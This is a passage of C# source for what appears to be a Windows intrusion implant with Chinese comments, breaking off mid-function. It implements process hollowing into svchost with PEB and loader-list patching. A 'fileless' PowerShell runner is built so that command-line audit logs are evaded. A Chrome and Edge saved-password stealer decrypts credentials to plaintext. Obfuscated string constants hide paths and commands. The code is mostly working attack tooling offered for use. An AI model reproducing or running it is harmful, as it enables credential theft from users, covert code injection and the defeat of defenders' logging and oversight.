using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static partial class EvasionMemory
    {
        static bool SafeToLoad(string dll)
        {
            string d = (dll ?? "").ToLowerInvariant();
            string[] bad = new string[] {
                "coremessaging", "windows.ui", "winrt", "combase",
                "dcomp", "d3d", "dxgi", "dwrite", "ole32", "oleaut",
                "audio", "mmdevapi", "winsqlite", "windowscodecs"
            };
            foreach (string b in bad)
                if (d.IndexOf(b, StringComparison.Ordinal) >= 0) return false;

            string[] good = new string[] {
                "kernel32", "ntdll", "user32", "advapi32", "gdi32",
                "shell32", "shlwapi", "msvcrt", "rpcrt4", "ws2_32",
                "crypt32", "bcrypt", "version", "psapi", "secur32",
                "iphlpapi", "winhttp", "wininet", "oleacc", "comctl32",
                "comdlg32", "uxtheme", "dwmapi", "setupapi", "wtsapi32",
                "netapi32", "userenv", "dbghelp", "powrprof", "imm32"
            };
            foreach (string g in good)
                if (d.IndexOf(g, StringComparison.Ordinal) >= 0) return true;
            return false;
        }

        /// <summary>
        /// 镂空后修正目标进程的 PEB 与 LDR 链表。
        ///
        /// 宿主映像被 NtUnmapViewOfSection 卸掉之后，目标进程的两处内核结构仍然
        /// 指向那块已释放的内存：
        ///   · PEB+0x10 ImageBaseAddress
        ///   · PEB+0x18 → PEB_LDR_DATA+0x10 InLoadOrderModuleList 链表里的
        ///     LDR_DATA_TABLE_ENTRY（+0x30 DllBase 指向已释放区域）
        /// 入口代码执行完、线程返回时，内核走 RtlUserThreadStart →
        /// LdrShutdownThread，遍历这张模块链表做卸载，一读 DllBase 就
        /// 0xC0000005。所以节写入正确 + IAT 修复正确仍然会崩。
        ///
        /// 做法：
        ///   ① PEB.ImageBaseAddress ← 新基址
        ///   ② 链表里 DllBase == 旧基址的那一项，改成新基址 + 新入口点 + 新 SizeOfImage
        /// </summary>
        static string PatchLdr(IntPtr hProc, IntPtr peb, long oldBase, long newBase,
                               int entryRva, int sizeOfImage)
        {
            var sb = new StringBuilder();
            try
            {
                // ① ImageBaseAddress
                byte[] nb = BitConverter.GetBytes(newBase);
                UIntPtr got;
                if (!WriteProcessMemory(hProc, (IntPtr)(peb.ToInt64() + 0x10),
                                        nb, (UIntPtr)8, out got))
                {
                    sb.Append("[WARN] 写 PEB.ImageBaseAddress 失败 (err ")
                      .Append(Marshal.GetLastWin32Error()).Append(")\n");
                    return sb.ToString();
                }
                sb.Append("[OK]   PEB.ImageBaseAddress → 0x").Append(newBase.ToString("X")).Append("\n");

                // ② 读 PEB.Ldr
                byte[] p8 = new byte[8];
                if (!ReadProcessMemory(hProc, (IntPtr)(peb.ToInt64() + 0x18),
                                       p8, (UIntPtr)8, out got))
                {
                    sb.Append("[WARN] 读 PEB.Ldr 失败\n");
                    return sb.ToString();
                }
                long ldr = BitConverter.ToInt64(p8, 0);
                if (ldr == 0)
                {
                    // CREATE_SUSPENDED 出来的进程，loader 还没跑过
                    // （LdrInitializeThunk 要等主线程恢复才执行），
                    // 所以 PEB.Ldr 为空、模块链表根本不存在，没有残留项要修。
                    // 这属于正常状态，不是失败。
                    sb.Append("[OK]   PEB.Ldr 未初始化（loader 尚未运行，无残留模块项需修）\n");
                    return sb.ToString();
                }

                // ③ InLoadOrderModuleList 是 LIST_ENTRY（Flink/Blink），
                //    链表头自身不是模块项，所以从 Flink 开始走。
                if (!ReadProcessMemory(hProc, (IntPtr)(ldr + 0x10), p8, (UIntPtr)8, out got))
                {
                    sb.Append("[WARN] 读 InLoadOrderModuleList 失败\n");
                    return sb.ToString();
                }
                long head = ldr + 0x10;
                long cur = BitConverter.ToInt64(p8, 0);
                int fixedN = 0, walked = 0;
                for (int i = 0; i < 512 && cur != 0 && cur != head; i++)
                {
                    walked++;
                    byte[] ent = new byte[0x50];
                    if (!ReadProcessMemory(hProc, (IntPtr)cur, ent, (UIntPtr)0x50, out got))
                        break;
                    long dllBase = BitConverter.ToInt64(ent, 0x30);
                    if (dllBase == oldBase)
                    {
                        byte[] b = BitConverter.GetBytes(newBase);
                        WriteProcessMemory(hProc, (IntPtr)(cur + 0x30), b, (UIntPtr)8, out got);
                        byte[] ep = BitConverter.GetBytes(newBase + entryRva);
                        WriteProcessMemory(hProc, (IntPtr)(cur + 0x38), ep, (UIntPtr)8, out got);
                        byte[] si = BitConverter.GetBytes((uint)sizeOfImage);
                        WriteProcessMemory(hProc, (IntPtr)(cur + 0x40), si, (UIntPtr)4, out got);
                        fixedN++;
                    }
                    cur = BitConverter.ToInt64(ent, 0);   // InLoadOrderLinks.Flink
                }
                sb.Append("[OK]   LDR 链表遍历 ").Append(walked)
                  .Append(" 项，修正 ").Append(fixedN).Append(" 项 DllBase\n");
                if (fixedN == 0)
                    sb.Append("[WARN] 链表里没找到 DllBase==0x")
                      .Append(oldBase.ToString("X")).Append(" 的项（宿主可能已被提前卸载）\n");
            }
            catch (Exception ex)
            {
                sb.Append("[WARN] PatchLdr 异常：").Append(ex.Message).Append("\n");
            }
            return sb.ToString();
        }

        /// <summary>RVA → 文件偏移（按节表换算）。</summary>
        static int RvaToOff(byte[] pe, int rva, int opt)
        {
            try
            {
                int peOff = BitConverter.ToInt32(pe, 0x3C);
                int fh = peOff + 4;
                int nSec = BitConverter.ToUInt16(pe, fh + 2);
                int optSize = BitConverter.ToUInt16(pe, fh + 16);
                int secOff = opt + optSize;
                for (int i = 0; i < nSec; i++)
                {
                    int s = secOff + i * 40;
                    if (s + 40 > pe.Length) break;
                    int vaddr = BitConverter.ToInt32(pe, s + 12);
                    int rawSize = BitConverter.ToInt32(pe, s + 16);
                    int rawPtr = BitConverter.ToInt32(pe, s + 20);
                    int vsize = BitConverter.ToInt32(pe, s + 8);
                    int span = vsize > rawSize ? vsize : rawSize;
                    if (rva >= vaddr && rva < vaddr + span)
                    {
                        int off = rawPtr + (rva - vaddr);
                        if (off < 0 || off >= pe.Length) return -1;
                        return off;
                    }
                }
            }
            catch (Exception) { }
            return -1;
        }

        static string ReadCStr(byte[] b, int off)
        {
            if (off < 0 || off >= b.Length) return "";
            int e = off;
            while (e < b.Length && b[e] != 0 && e - off < 256) e++;
            if (e == off) return "";
            try { return Encoding.ASCII.GetString(b, off, e - off); }
            catch (Exception) { return ""; }
        }

        [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr LoadLibraryA(string name);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool ReadProcessMemory(IntPtr proc, IntPtr addr, byte[] buf,
                                             UIntPtr size, out UIntPtr read);

        /// <summary>
        /// 修正一段节数据里落在重定位表内的地址。
        ///
        /// PE 重定位表结构（DataDirectory[5]）：
        ///   IMAGE_BASE_RELOCATION { DWORD VirtualAddress; DWORD SizeOfBlock; }
        ///   后跟 (SizeOfBlock-8)/2 个 WORD，高 4 位是类型、低 12 位是页内偏移。
        ///   只处理类型 3（IMAGE_REL_BASED_HIGHLIGHT，x64 上即 64 位绝对地址）。
        /// </summary>
        static void ApplyRelocs(byte[] body, int secVaddr, int secSize,
                                byte[] pe, int opt, int ddOff, long delta)
        {
            if (ddOff + 6 * 8 > pe.Length) return;
            int relRva = BitConverter.ToInt32(pe, ddOff + 5 * 8);
            int relSize = BitConverter.ToInt32(pe, ddOff + 5 * 8 + 4);
            if (relRva <= 0 || relSize <= 0) return;

            // 把 RVA 转文件偏移（找它落在哪个节里）
            int fh = 0;
            int peOff = BitConverter.ToInt32(pe, 0x3C);
            fh = peOff + 4;
            int nSec = BitConverter.ToUInt16(pe, fh + 2);
            int optSize = BitConverter.ToUInt16(pe, fh + 16);
            int secOff = opt + optSize;
            int relPtr = -1;
            for (int i = 0; i < nSec; i++)
            {
                int s = secOff + i * 40;
                if (s + 40 > pe.Length) break;
                int vaddr = BitConverter.ToInt32(pe, s + 12);
                int rawSize = BitConverter.ToInt32(pe, s + 16);
                int rawPtr = BitConverter.ToInt32(pe, s + 20);
                int vsize = BitConverter.ToInt32(pe, s + 8);
                int span = vsize > rawSize ? vsize : rawSize;
                if (relRva >= vaddr && relRva < vaddr + span)
                {
                    relPtr = rawPtr + (relRva - vaddr);
                    break;
                }
            }
            if (relPtr <= 0 || relPtr >= pe.Length) return;

            int end = relPtr + relSize;
            if (end > pe.Length) end = pe.Length;
            int p = relPtr;
            while (p + 8 <= end)
            {
                int pageRva = BitConverter.ToInt32(pe, p);
                int blockSize = BitConverter.ToInt32(pe, p + 4);
                if (blockSize < 8 || p + blockSize > end) break;
                int n = (blockSize - 8) / 2;
                for (int k = 0; k < n; k++)
                {
                    int at = p + 8 + k * 2;
                    if (at + 2 > end) break;
                    int ent = BitConverter.ToUInt16(pe, at);
                    int type = (ent >> 12) & 0xF;
                    int off = ent & 0xFFF;
                    if (type != 3) continue;      // 只要 64 位绝对地址
                    int targetRva = pageRva + off;
                    // 该地址落在当前这个节里才归我们处理
                    int inSec = targetRva - secVaddr;
                    if (inSec < 0 || inSec + 8 > secSize) continue;
                    long v = BitConverter.ToInt64(body, inSec);
                    v += delta;
                    byte[] nb = BitConverter.GetBytes(v);
                    Buffer.BlockCopy(nb, 0, body, inSec, 8);
                }
                p += blockSize;
            }
        }

        static string HostExe()
        {
            // 优先 svchost：签名合法、进程多、消失一个不显眼
            string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
            string[] cands = new string[] { D(YjStringsMemory.K14), D(YjStringsMemory.K13), D(YjStringsMemory.K17) };
            foreach (string c in cands)
            {
                try
                {
                    string p = Path.Combine(sys, c);
                    if (File.Exists(p)) return p;
                }
                catch (Exception) { }
            }
            return "";
        }

        // ============================================ ③ 无文件 PowerShell ==
        /// <summary>
        /// 把脚本用 UTF-16LE 编码后走 -EncodedCommand 执行。
        ///
        /// 比 shell cmd="powershell -Command ..." 强的地方：命令行审计（4688 /
        /// Sysmon 1）记录的是 base64 串，不是明文脚本，即使事后解码也拿不到当时
        /// 屏幕上打了什么的直觉证据。配合 pslog 关掉 4104，这条链上的字面证据
        /// 就断干净了。
        /// </summary>
        public static string M3(string script, int timeoutMs)
        {
            if (script == null || script.Trim().Length == 0)
                return "[FAIL] 需要 script=<PowerShell 脚本>\n";

            byte[] uni = Encoding.Unicode.GetBytes(script);
            string enc = Convert.ToBase64String(uni);

            string ps = PsExe();
            // -OutputFormat Text 是必须的：不加时 PowerShell 一旦往 stderr 写东西，
            // 就会把整个输出流序列化成 CLIXML（#< CLIXML 开头那坨 XML），真正的
            // 结果被埋在 <S S="Error"> 标签里，肉眼没法看。
            // 它必须排在 -EncodedCommand 之前，-EncodedCommand 是「取下一个参数」
            // 型开关，后面再跟任何东西都会被当成命令内容。
            string prefix = D(YjStringsMemory.K20);          // "... -EncodedCommand "
            int at = prefix.IndexOf("-EncodedCommand", StringComparison.Ordinal);
            string args = at > 0
                ? prefix.Substring(0, at) + "-OutputFormat Text " + prefix.Substring(at) + enc
                : prefix + "-OutputFormat Text " + enc;
            var sb = new StringBuilder();
            sb.Append("===== 无文件 PowerShell =====\n");
            sb.Append("脚本长度 : ").Append(script.Length).Append(" 字符\n");
            sb.Append("编码长度 : ").Append(enc.Length).Append(" 字符（UTF-16LE base64）\n");
            sb.Append("宿主     : ").Append(ps).Append("\n");
            sb.Append("----------------------------------------\n");
            int t = timeoutMs > 0 ? timeoutMs : 60000;
            sb.Append(Util.RunCapture(ps, args, t));
            return sb.ToString();
        }

        static string PsExe()
        {
            // System32 根目录下没有 powershell.exe，它在 WindowsPowerShell\v1.0\
            try
            {
                string win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
                string p = Path.Combine(win, D(YjStringsMemory.K16));
                if (File.Exists(p)) return p;
            }
            catch (Exception) { }
            return D(YjStringsMemory.K15);
        }

        // ============================================ ④ 浏览器密码解密 ==
        /// <summary>
        /// 解 Chrome / Edge 的保存密码，输出明文表格。
        ///
        /// 链路：
        ///   Local State → os_crypt.encrypted_key（base64）
        ///     → 去前 5 字节 "DPAPI" → CryptUnprotectData → 32 字节 AES key
        ///   Login Data（SQLite）→ 极简页解析器读 logins 表
        ///     → password_value 前 3 字节是 "v10"/"v20" → 后 12 字节 nonce
        ///     → 剩余是 ciphertext+tag → AES-256-GCM 解密
        ///
        /// v20（Chrome 127+ 的 App-Bound Encryption）的 key 由一个独立的 COM 服务
        /// 保护，DPAPI 直接解会失败，这时会明确报出来，而不是给一堆乱码。
        /// </summary>
        public static string M4(string browser, bool showUser)
        {
            var sb = new StringBuilder();
            string which = (browser ?? "all").Trim().ToLowerInvariant();
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

            var targets = new List<string[]>();
            if (which == "chrome" || which == "all")
            {
                targets.Add(new string[] { "Chrome",
                    Path.Combine(local, D(YjStringsMemory.K01)),
                    Path.Combine(local, D(YjStringsMemory.K03)) });
            }
            if (which == "edge" || which == "all")
            {
                targets.Add(new string[] { "Edge",
                    Path.Combine(local, D(YjStringsMemory.K02)),
                    Path.Combine(local, D(YjStringsMemory.K04)) });
            }
            if (targets.Count == 0)
                return "[FAIL] browser 只接受 chrome / edge / all\n";

            foreach (string[] t in targets)
            {
                sb.Append("===== ").Append(t[0]).Append(" =====\n");
                if (!File.Exists(t[2]))
                {
                    sb.Append("[--]   未安装或该用户没有保存过密码\n");
                    sb.Append("       查找路径：").Append(t[2]).Append("\n\n");
                    continue;
                }

                byte[] key = GetAesKey(t[1], sb);
                if (key == null || key.Length != 32)
                {
                    sb.Append("[FAIL] 拿不到 AES key，跳过\n\n");
                    continue;
                }
                sb.Append("[OK]   AES-256 key 已解出（DPAPI，当前用户上下文）\n");

                int total = 0, dec = 0, failed = 0, v20 = 0;
                try
                {
                    byte[] db = ReadShared(t[2]);
                    if (db == null)
                    {
                        sb.Append("[FAIL] 读不到 Login Data（文件被独占锁住）\n\n");
                        continue;
                    }
                    List<string[]> rows = SqliteLogins(db);
                    total = rows.Count;
                    foreach (string[] r in rows)
                    {
                        string url = r[0], user = r[1];
                        byte[] pv = StrToBytes(r[2]);
                        string pass;
                        if (pv == null || pv.Length < 15)
                        {
                            pass = "（空）";
                        }
                        else
                        {
                            string tag3 = Encoding.ASCII.GetString(pv, 0, 3);
                            if (tag3 == "v20")
                            {
                                pass = "（v20 App-Bound，需 COM 服务解密）";
                                v20++;
                            }
                            else if (tag3 == "v10")
                            {
                                pass = DecryptGcm(key, pv) ?? "（解密失败）";
                                if (pass == "（解密失败）") failed++;
                                else dec++;
                            }
                            else
                            {
                                // 老版本：整段都是 DPAPI blob
                                pass = DpapiString(pv) ?? "（DPAPI 解密失败）";
                                if (pass.EndsWith("失败）")) failed++;
                                else dec++;
                            }
                        }
                        sb.Append("  ").Append(url).Append("\n");
                        if (showUser)
                            sb.Append("    用户 : ").Append(user.Length > 0 ? user : "（空）").Append("\n");
                        sb.Append("    密码 : ").Append(pass).Append("\n");
                    }
                }
                catch (Exception ex)
                {
                    sb.Append("[FAIL] 读库失败：").Append(ex.GetType().Name)
                      .Append(": ").Append(ex.Message).Append("\n");
                }

                sb.Append("----------------------------------------\n");
                sb.Append("共 ").Append(total).Append(" 条：明文 ").Append(dec)
                  .Append("，失败 ").Append(failed);
                if (v20 > 0) sb.Append("，v20 未解 ").Append(v20);
                sb.Append("\n\n");
            }

            if (sb.ToString().IndexOf("密码 : ") < 0)
                sb.Append("提示：Chrome 需处于关闭状态才能读到完整数据；\n" +
                          "若登录库被占用，用 shell cmd=\"taskkill /f /im chrome.exe\" 后再试。\n");
            return sb.ToString();
        }

        static byte[] GetAesKey(string localState, StringBuilder sb)
        {
            try
            {
                if (!File.Exists(localState))
                {
                    sb.Append("[FAIL] 缺 Local State：").Append(localState).Append("\n");
                    return null;
                }
                string js = File.ReadAllText(localState, Encoding.UTF8);
                int i = js.IndexOf("\"" + D(YjStringsMemory.K05) + "\"", StringComparison.Ordinal);
                if (i < 0) { sb.Append("[FAIL] Local State 里没有 encrypted_key\n"); return null; }
                int c = js.IndexOf(':', i);
                int q1 = js.IndexOf('"', c + 1);
                int q2 = js.IndexOf('"', q1 + 1);
                if (q1 < 0 || q2 < 0) { sb.Append("[FAIL] encrypted_key 格式异常\n"); return null; }
                string b64 = js.Substring(q1 + 1, q2 - q1 - 1);

                byte[] blob = Convert.FromBase64String(b64);
                // 前 5 字节是 ASCII "DPAPI" 标记
                if (blob.Length <= 5) { sb.Append("[FAIL] encrypted_key 太短\n"); return null; }
                byte[] enc = new byte[blob.Length - 5];
                Buffer.BlockCopy(blob, 5, enc, 0, enc.Length);

                byte[] key = DpapiBytes(enc);
                if (key == null)
                {
                    sb.Append("[FAIL] DPAPI 解 encrypted_key 失败\n");
                    sb.Append("       常见原因：当前用户不是保存密码的那个用户，\n");
                    sb.Append("       或 Chrome 已升级到 App-Bound Encryption（v20）\n");
                }
                return key;
            }
            catch (Exception ex)
            {
                sb.Append("[FAIL] 取 key 异常：").Append(ex.Message).Append("\n");
                return null;
            }
        }

        static byte[] DpapiBytes(byte[] data)
        {
            if (data == null || data.Length == 0) return null;
            IntPtr pin = Marshal.AllocHGlobal(data.Length);
            try
            {
                Marshal.Copy(data, 0, pin, data.Length);
                var inBlob = new DATA_BLOB();
                inBlob.cbData = data.Length;
                inBlob.pbData = pin;
                DATA_BLOB outBlob;
                bool ok = CryptUnprotectData(ref inBlob, IntPtr.Zero, IntPtr.Zero,
                                             IntPtr.Zero, IntPtr.Zero, 0, out outBlob);
                if (!ok || outBlob.pbData == IntPtr.Zero) return null;
                try
                {
                    byte[] r = new byte[outBlob.cbData];
                    Marshal.Copy(outBlob.pbData, r, 0, outBlob.cbData);
                    return r;
                }
                finally { LocalFree(outBlob.pbData); }
            }
            catch (Exception) { return null; }
            finally { Marshal.FreeHGlobal(pin); }
        }

        static string DpapiString(byte[] data)
        {
            byte[] r = DpapiBytes(data);
            if (r == null) return null;
            try { return Encoding.UTF8.GetString(r); }
            catch (Exception) { return null; }
        }

        /// <summary>AES-256-GCM 解密：v10(3) + nonce(12) + ciphertext + tag(16)。</summary>
        static string DecryptGcm(byte[] key, byte[] blob)
        {
            IntPtr hAlg = IntPtr.Zero, hKey = IntPtr.Zero;
            IntPtr pNonce = IntPtr.Zero, pTag = IntPtr.Zero, pInfo = IntPtr.Zero;
            try
            {
                int st = BCryptOpenAlgorithmProvider(out hAlg, "AES", null, 0);
                if (st != 0) return null;
                // BCRYPT_CHAIN_MODE_GCM = "ChainingModeGCM"（UTF-16，含结尾 0）
                byte[] mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
                st = BCryptSetProperty(hAlg, "ChainingMode", mode, mode.Length, 0);
                if (st != 0) return null;
                st = BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, key, key.Length, 0);
                if (st != 0) return null;

                int ctLen = blob.Length - 3 - 12 - 16;
                if (ctLen <= 0) return "";

                pNonce = Marshal.AllocHGlobal(12);
                Marshal.Copy(blob, 3, pNonce, 12);
                pTag = Marshal.AllocHGlobal(16);
                Marshal.Copy(blob, 3 + 12 + ctLen, pTag, 16);

                byte[] ct = new byte[ctLen];
                Buffer.BlockCopy(blob, 3 + 12, ct, 0, ctLen);

                var info = new BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO();
                info.cbSize = Marshal.SizeOf(typeof(BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO));
                info.dwInfoVersion = 1;
                info.pbNonce = pNonce;
                info.cbNonce = 12;
                info.pbTag = pTag;
                info.cbTag = 16;
                pInfo = Marshal.AllocHGlobal(info.cbSize);
                Marshal.StructureToPtr(info, pInfo, false);

                byte[] outBuf = new byte[ctLen];
                int produced;
                st = BCryptDecrypt(hKey, ct, ctLen, pInfo, null, 0,
                                   outBuf, ctLen, out produced, 0);
                if (st != 0) return null;
                if (produced <= 0) return "";
                return Encoding.UTF8.GetString(outBuf, 0, produced);
            }
            catch (Exception) { return null; }
            finally
            {
                if (pInfo != IntPtr.Zero) Marshal.FreeHGlobal(pInfo);
                if (pTag != IntPtr.Zero) Marshal.FreeHGlobal(pTag);
                if (pNonce != IntPtr.Zero) Marshal.FreeHGlobal(pNonce);
                if (hKey != IntPtr.Zero) BCryptDestroyKey(hKey);
                if (hAlg != IntPtr.Zero) BCryptCloseAlgorithmProvider(hAlg, 0);
            }
        }

        /// <summary>
        /// 以共享模式读文件。
        /// Chrome/Edge 运行时对 Login Data 持有 FileShare.None 独占锁，
        /// File.ReadAllBytes 必然抛 IOException。用 FileShare.ReadWrite 打开能读到
        /// 内容，SQLite 页是追加写的，读到的是某个一致快照附近的数据，对取出已
        /// 保存的密码这个用途足够。
        /// </summary>
        static byte[] ReadShared(string path)
        {
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read,
                                               FileShare.ReadWrite | FileShare.Delete))
                {
                    int n = (int)fs.Length;
                    if (n <= 0 || n > 256 * 1024 * 1024) return null;
                    byte[] buf = new byte[n];
                    int got = 0;
                    while (got < n)
                    {
                        int r = fs.Read(buf, got, n - got);
                        if (r <= 0) break;
                        got += r;
                    }
                    if (got == n) return buf;
                    byte[] part = new byte[got];
                    Buffer.BlockCopy(buf, 0, part, 0, got);
                    return part;
                }
            }
            catch (Exception) { return null; }
        }

        static byte[] StrToBytes(string s)
        {
            // SqliteLogins 把 blob 用 base64 传出来，避免字符串化破坏二进制
            if (s == null || s.Length == 0) return null;
            try { return Convert.FromBase64String(s); }
            catch (Exception) { return null; }
        }

        // ---- 极简 SQLite 表扫描：只处理 table leaf 页 ----
        /// <summary>
        /// 不引第三方驱动的 SQLite 读取器。只做一件事：遍历所有 B-tree 页，找出
        /// type=13（table leaf）的页，解析每个 cell 的 record，返回全是文本的前
        /// 三列。对 Chrome 的 logins 表（origin_url, username_value,
        /// password_value）足够；overflow 页（超长记录）不处理，密码字段远达不到
        /// 那个长度。
        /// </summary>
        static List<string[]> SqliteLogins(byte[] db)
        {
            var outp = new List<string[]>();
            if (db == null || db.Length < 100) return outp;

            // 文件头 offset 16 是页大小（大端 2 字节，值 1 表示 65536）
            int pageSize = (db[16] << 8) | db[17];
            if (pageSize == 1) pageSize = 65536;
            if (pageSize < 512 || pageSize > 65536) return outp;

            // ---- ① 从 sqlite_master 里找 logins 表的根页和建表语句 ----
            // 不能假设列序。Edge 131+ 的 logins 表是：
            //   origin_url, action_url, username_element, username_value,
            //   password_element, password_value, submit_element, ...
            // password_value 在第 6 列而不是第 3 列。硬编码列序取到的是
            // username_element（"login_field" 这种），密码永远解不出来。
            int rootPage = 0;
            string createSql = null;
            var master = new List<byte[]>();
            WalkTable(db, pageSize, 1, master, 0);
            foreach (byte[] rec in master)
            {
                string[] c = ParseRecord(rec, 0, rec.Length);
                if (c == null || c.Length < 5) continue;
                if ((c[0] ?? "") != "table") continue;
                if ((c[1] ?? "") != "logins") continue;
                long rp;
                if (!long.TryParse(c[3] ?? "", out rp)) continue;
                rootPage = (int)rp;
                createSql = c[4];
                break;
            }
            if (rootPage <= 0)
                return outp;

            // ---- ② 从 CREATE TABLE 语句里取列名顺序 ----
            List<string> colNames = ParseColumnNames(createSql);
            int iUrl = IndexOfCol(colNames, "origin_url");
            int iUser = IndexOfCol(colNames, "username_value");
            int iPass = IndexOfCol(colNames, "password_value");

            // ---- ③ 遍历 logins 表的所有叶页 ----
            var rows = new List<byte[]>();
            WalkTable(db, pageSize, rootPage, rows, 0);
            foreach (byte[] rec in rows)
            {
                try
                {
                    string[] c = ParseRecord(rec, 0, rec.Length);
                    if (c == null || c.Length < 2) continue;

                    string url = Pick(c, iUrl);
                    string user = Pick(c, iUser);
                    string pass = Pick(c, iPass);

                    // 列名没对上（老版本或视图）→ 退化到特征识别
                    if (url == null || url.Length == 0 ||
                        (url.IndexOf("://", StringComparison.Ordinal) < 0 &&
                         url.IndexOf('.') < 0))
                    {
                        url = null;
                        foreach (string v in c)
                        {
                            if (v != null && v.IndexOf("://", StringComparison.Ordinal) > 0)
                            { url = v; break; }
                        }
                    }
                    if (pass == null || pass.Length == 0)
                    {
                        foreach (string v in c)
                        {
                            byte[] b = StrToBytes(v);
                            if (b == null || b.Length < 15) continue;
                            string t3 = Encoding.ASCII.GetString(b, 0, 3);
                            if (t3 == "v10" || t3 == "v20") { pass = v; break; }
                        }
                    }
                    if (url == null || url.Length == 0) continue;
                    outp.Add(new string[] { url, user ?? "", pass ?? "" });
                }
                catch (Exception) { }
            }
            return outp;
        }

        static string Pick(string[] c, int i)
        {
            if (i < 0 || i >= c.Length) return null;
            return c[i];
        }

        static int IndexOfCol(List<string> names, string want)
        {
            if (names == null) return -1;
            for (int i = 0; i < names.Count; i++)
                if (string.Equals(names[i], want, StringComparison.OrdinalIgnoreCase)) return i;
            return -1;
        }

        /// <summary>从 CREATE TABLE 语句里提取列名（按声明顺序）。</summary>
        static List<string> ParseColumnNames(string sql)
        {
            var list = new List<string>();
            if (sql == null) return list;
            int lp = sql.IndexOf('(');
            if (lp < 0) return list;
            // 找与之匹配的右括号（类型里可能有 DECIMAL(10,2) 这种嵌套）
            int depth = 0, rp = -1;
            for (int i = lp; i < sql.Length; i++)
            {
                if (sql[i] == '(') depth++;
                else if (sql[i] == ')') { depth--; if (depth == 0) { rp = i; break; } }
            }
            if (rp < 0) return list;

            string body = sql.Substring(lp + 1, rp - lp - 1);
            var parts = new List<string>();
            depth = 0;
            int start = 0;
            for (int i = 0; i < body.Length; i++)
            {
                char ch = body[i];
                if (ch == '(') depth++;
                else if (ch == ')') depth--;
                else if (ch == ',' && depth == 0)
                {
                    parts.Add(body.Substring(start, i - start));
                    start = i + 1;
                }
            }
            parts.Add(body.Substring(start));

            string[] kw = new string[] { "CONSTRAINT", "PRIMARY", "UNIQUE", "CHECK", "FOREIGN" };
            foreach (string p in parts)
            {
                string t = p.Trim();
                if (t.Length == 0) continue;
                bool skip = false;
                foreach (string k in kw)
                    if (t.StartsWith(k, StringComparison.OrdinalIgnoreCase)) { skip = true; break; }
                if (skip) continue;
                // 第一段是列名，可能被 " " ` [ ] 包起来
                int sp = 0;
                while (sp < t.Length && t[sp] != ' ' && t[sp] != '\t') sp++;
                string nm = t.Substring(0, sp).Trim();
                nm = nm.Trim('"', '\'', '`', '[', ']');
                if (nm.Length > 0) list.Add(nm);
            }
            return list;
        }

        /// <summary>
        /// 递归遍历一张表的 B-tree，把所有 table-leaf 记录的 payload 收集出来。
        /// type 5 = interior（有子页指针），type 13 = leaf（有记录）。
        /// 不处理 overflow 页，密码字段远达不到溢出阈值。
        /// </summary>
        static void WalkTable(byte[] db, int pageSize, int pageNo, List<byte[]> rows, int depth)
        {
            if (depth > 24 || pageNo <= 0) return;
            int off = (pageNo - 1) * pageSize;
            if (off < 0 || off + 8 > db.Length) return;
            int ph = (pageNo == 1) ? 100 : 0;
            if (off + ph + 8 > db.Length) return;

            int type = db[off + ph];
            int ncell = (db[off + ph + 3] << 8) | db[off + ph + 4];
            if (ncell < 0 || ncell > 20000) return;

            if (type == 5)
            {
                for (int i = 0; i < ncell; i++)
                {
                    int ptrAt = off + ph + 12 + i * 2;
                    if (ptrAt + 2 > db.Length) break;
                    int cellAt = off + ((db[ptrAt] << 8) | db[ptrAt + 1]);
                    if (cellAt + 4 > db.Length) continue;
                    int child = (db[cellAt] << 24) | (db[cellAt + 1] << 16)
                              | (db[cellAt + 2] << 8) | db[cellAt + 3];
                    WalkTable(db, pageSize, child, rows, depth + 1);
                }
                // 页头 +8 处是最右子页
                int rpAt = off + ph + 8;
                if (rpAt + 4 <= db.Length)
                {
                    int child = (db[rpAt] << 24) | (db[rpAt + 1] << 16)
                              | (db[rpAt + 2] << 8) | db[rpAt + 3];
                    WalkTable(db, pageSize, child, rows, depth + 1);
                }
                return;
            }
            if (type != 13) return;

            for (int i = 0; i < ncell; i++)
            {
                int ptrAt = off + ph + 8 + i * 2;
                if (ptrAt + 2 > db.Length) break;
                int cellAt = off + ((db[ptrAt] << 8) | db[ptrAt + 1]);
                if (cellAt <= 0 || cellAt >= db.Length) continue;
                int pos = cellAt;
                long plen = Varint(db, ref pos);
                Varint(db, ref pos);                       // rowid
                if (plen <= 0 || plen > 8 * 1024 * 1024) continue;

                int X = pageSize - 35;
                int local;
                if (plen <= X) local = (int)plen;
                else
                {
                    int M = ((pageSize - 12) * 32 / 255) - 23;
                    local = M + (int)((plen - M) % (pageSize - 4));
                }
                if (local <= 0 || pos + local > db.Length) continue;
                byte[] rec = new byte[local];
                Buffer.BlockCopy(db, pos, rec, 0, local);
                rows.Add(rec);
            }
        }

        static long Varint(byte[] b, ref int pos)
        {
            long v = 0;
            for (int i = 0; i < 9; i++)
            {
                if (pos >= b.Length) return v;
                byte c = b[pos++];
                if (i == 8) { v = (v << 8) | c; break; }
                // (uint) 这一层不能省：c & 0x7F 是 int，直接 (long) 转换在
                // IL 里是 conv.i8，编译器无法证明高 25 位为 0，会报 CS0675
                // 「在有符号扩展的操作数上使用了按位或」。先转 uint 再转
                // long 就是零扩展，语义相同且不留警告。
                v = (v << 7) | (long)(uint)(c & 0x7F);
                if ((c & 0x80) == 0) break;
            }
            return v;
        }

        /// <summary>解析一个 record，返回各列的字符串表示（blob 用 base64）。</summary>
        static string[] ParseRecord(byte[] b, int start, int len)
        {
            int pos = start;
            long hdrLen = Varint(b, ref pos);
            // SQLite 的 record header 长度 varint 包含它自己的字节。
            // 所以头部终点是 start + hdrLen，不是 pos + hdrLen
            // 写成后者会让 body 整体前移 1 字节，每个字段都丢掉首字符
            // （"https://..." 变成 "ttps://..."，密码 blob 的 "v10" 变成 "10"）。
            if (hdrLen <= 0 || hdrLen > len) return null;
            int hdrEnd = start + (int)hdrLen;
            if (hdrEnd > start + len || hdrEnd > b.Length) return null;

            var types = new List<long>();
